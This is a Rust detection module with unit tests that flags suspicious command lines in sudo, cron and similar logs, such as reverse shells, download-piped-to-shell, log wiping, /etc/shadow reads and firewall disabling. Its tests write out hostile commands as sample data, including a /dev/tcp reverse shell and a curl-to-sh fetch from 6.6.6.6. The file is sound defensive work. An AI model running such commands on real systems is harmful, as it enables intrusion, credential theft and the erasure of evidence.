// suspicious command lines, from sudo, cron and anything that logs what it runs

use std::collections::BTreeMap;

use super::finding::{Finding, Rule};
use crate::core::telemetry_event::{EventType, Severity, TelemetryEvent};

struct Pattern {
    rule: Rule,
    what: &'static str,
    // matches when every needle of any one group is present, in lowercase
    any_of: &'static [&'static [&'static str]],
}

const fn rule(
    name: &'static str,
    severity: Severity,
    tactic: &'static str,
    technique: &'static str,
    recommendation: &'static str,
) -> Rule {
    Rule { name, severity, tactic, technique, recommendation }
}

const PATTERNS: &[Pattern] = &[
    Pattern {
        rule: rule(
            "reverse_shell",
            Severity::Critical,
            "execution",
            "T1059.004",
            "isolate the host now and look for the remote end of the connection",
        ),
        what: "reverse shell",
        any_of: &[
            &["/dev/tcp/"],
            &["nc ", " -e "],
            &["ncat ", " -e "],
            &["socat", "exec:"],
            &["mkfifo", "nc "],
            &["python", "socket", "subprocess"],
            &["perl", "socket", "exec"],
        ],
    },
    Pattern {
        rule: rule(
            "download_and_run",
            Severity::High,
            "command and control",
            "T1105",
            "fetch a copy of the downloaded script for analysis and check what it changed",
        ),
        what: "download piped into a shell",
        any_of: &[
            &["curl", "| sh"],
            &["curl", "| bash"],
            &["curl", "|sh"],
            &["curl", "|bash"],
            &["wget", "| sh"],
            &["wget", "| bash"],
            &["wget", "|sh"],
            &["wget", "|bash"],
            &["base64 -d", "| sh"],
            &["base64 -d", "| bash"],
        ],
    },
    Pattern {
        rule: rule(
            "powershell_download",
            Severity::High,
            "execution",
            "T1059.001",
            "collect the script block logs and check for follow up activity on the host",
        ),
        what: "powershell download and run",
        any_of: &[
            &["downloadstring"],
            &["iex", "net.webclient"],
            &["iex", "invoke-webrequest"],
            &["powershell", "-encodedcommand"],
            &["powershell", " -enc "],
        ],
    },
    Pattern {
        rule: rule(
            "log_tampering",
            Severity::Critical,
            "defense evasion",
            "T1070.002",
            "preserve the remaining logs off the host before doing anything else",
        ),
        what: "log removal",
        any_of: &[
            &["rm ", "/var/log"],
            &["shred", "/var/log"],
            &["truncate", "/var/log"],
            &["journalctl", "--vacuum"],
            &["wevtutil", " cl "],
            &["> /var/log"],
        ],
    },
    Pattern {
        rule: rule(
            "history_tampering",
            Severity::High,
            "defense evasion",
            "T1070.003",
            "compare with audit logs for the commands that were hidden",
        ),
        what: "shell history removal",
        any_of: &[&["history -c"], &["rm ", "_history"], &["unset histfile"], &["histsize=0"]],
    },
    Pattern {
        rule: rule(
            "credential_file_access",
            Severity::High,
            "credential access",
            "T1003.008",
            "rotate the passwords of every local account on the host",
        ),
        what: "password hash access",
        any_of: &[&["/etc/shadow"], &["unshadow"]],
    },
    Pattern {
        rule: rule(
            "ssh_key_added",
            Severity::High,
            "persistence",
            "T1098.004",
            "review authorized_keys for keys nobody recognizes",
        ),
        what: "change to authorized ssh keys",
        any_of: &[&["authorized_keys"]],
    },
    Pattern {
        rule: rule(
            "account_created",
            Severity::Medium,
            "persistence",
            "T1136.001",
            "confirm the new account was requested, remove it otherwise",
        ),
        what: "new local account",
        any_of: &[&["useradd "], &["adduser "], &["net user ", " /add"], &["new user: name="]],
    },
    Pattern {
        rule: rule(
            "admin_group_changed",
            Severity::High,
            "persistence",
            "T1098",
            "confirm the group change was requested, revert it otherwise",
        ),
        what: "account added to an admin group",
        any_of: &[
            &["localgroup administrators", "/add"],
            &["usermod", "sudo"],
            &["usermod", "wheel"],
            &["gpasswd -a", "sudo"],
            &["gpasswd -a", "wheel"],
        ],
    },
    Pattern {
        rule: rule(
            "cron_changed",
            Severity::Medium,
            "persistence",
            "T1053.003",
            "review the crontab for jobs nobody recognizes",
        ),
        what: "scheduled job change",
        any_of: &[&["crontab -e"], &["crontab -"], &["/etc/cron"]],
    },
    Pattern {
        rule: rule(
            "firewall_disabled",
            Severity::High,
            "defense evasion",
            "T1562.004",
            "turn the firewall back on and check what connected in the meantime",
        ),
        what: "firewall switched off",
        any_of: &[
            &["ufw disable"],
            &["iptables -f"],
            &["systemctl stop firewalld"],
            &["setenforce 0"],
        ],
    },
];

fn matches(pattern: &Pattern, text: &str) -> bool {
    pattern.any_of.iter().any(|group| group.iter().all(|needle| text.contains(needle)))
}

// the command if there is one, otherwise the message of things that report what they execute.
// other messages are skipped: an http log that mentions /etc/shadow is a request, not a command
fn command_text(event: &TelemetryEvent) -> Option<String> {
    let process = event.process_name.as_deref().unwrap_or_default().to_ascii_lowercase();
    let reports_commands = event.event_type == EventType::ProcessExecution
        || ["useradd", "usermod", "audit", "bash", "sh", "powershell", "powershell.exe"]
            .contains(&process.as_str());
    let text = match &event.command {
        Some(command) => command,
        None if reports_commands => &event.message,
        None => return None,
    };
    Some(text.to_ascii_lowercase())
}

// what system packages do on their own, such as debian's "test -x /etc/cron.daily/x"
fn is_routine(text: &str) -> bool {
    text.contains("run-parts")
        || text.starts_with("test -")
        || text.starts_with("[ -")
        || text.starts_with("command -v")
}

pub fn detect(events: &[&TelemetryEvent]) -> Vec<Finding> {
    let mut seen: BTreeMap<(usize, &str, &str), Vec<&TelemetryEvent>> = BTreeMap::new();
    for &event in events {
        let Some(text) = command_text(event).filter(|t| !is_routine(t)) else { continue };
        for (i, _) in PATTERNS.iter().enumerate().filter(|(_, p)| matches(p, &text)) {
            let user = event.username.as_deref().unwrap_or("");
            seen.entry((i, &event.hostname, user)).or_default().push(event);
        }
    }
    seen.into_iter()
        .map(|((i, host, user), evidence)| {
            let pattern = &PATTERNS[i];
            let who = if user.is_empty() { String::new() } else { format!(" by {user}") };
            let text = evidence[0].command.as_deref().unwrap_or(&evidence[0].message);
            let shown: String = text.chars().take(200).collect();
            let title = format!("{} on {host}{who}", pattern.what);
            pattern.rule.finding(&[pattern.rule.name, host, user], title, shown, None, &evidence)
        })
        .collect()
}

#[cfg(test)]
mod tests {
    use crate::engine::parse_lines;

    fn rules_for(command: &str) -> Vec<String> {
        let line = format!(
            "Mar 10 10:00:00 web sudo: eve : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND={command}"
        );
        let events = parse_lines([line.as_str()].into_iter(), "t");
        super::detect(&events.iter().collect::<Vec<_>>()).into_iter().map(|f| f.rule).collect()
    }

    #[test]
    fn flags_attacker_commands() {
        for (command, rule) in [
            ("/bin/bash -c bash -i >& /dev/tcp/6.6.6.6/4444 0>&1", "reverse_shell"),
            ("/usr/bin/curl http://6.6.6.6/x.sh | sh", "download_and_run"),
            ("/bin/rm -rf /var/log/auth.log", "log_tampering"),
            ("/bin/cat /etc/shadow", "credential_file_access"),
            ("/usr/sbin/useradd -m helper", "account_created"),
            ("/usr/sbin/usermod -aG sudo helper", "admin_group_changed"),
            ("net localgroup administrators jdoe /add", "admin_group_changed"),
            ("/usr/sbin/ufw disable", "firewall_disabled"),
        ] {
            assert_eq!(rules_for(command), [rule], "{command}");
        }
    }

    #[test]
    fn leaves_ordinary_commands_alone() {
        for command in [
            "/usr/bin/apt update",
            "/bin/systemctl restart nginx",
            "/usr/bin/tail -f /var/log/syslog",
            "/usr/bin/curl -fsS https://example.org/health",
        ] {
            assert!(rules_for(command).is_empty(), "{command}");
        }
    }

    #[test]
    fn a_web_request_is_not_a_command() {
        let line = "Mar 10 10:00:00 web nginx[1]: GET /../../etc/shadow 404";
        let events = parse_lines([line].into_iter(), "t");
        assert!(super::detect(&events.iter().collect::<Vec<_>>()).is_empty());
    }
}
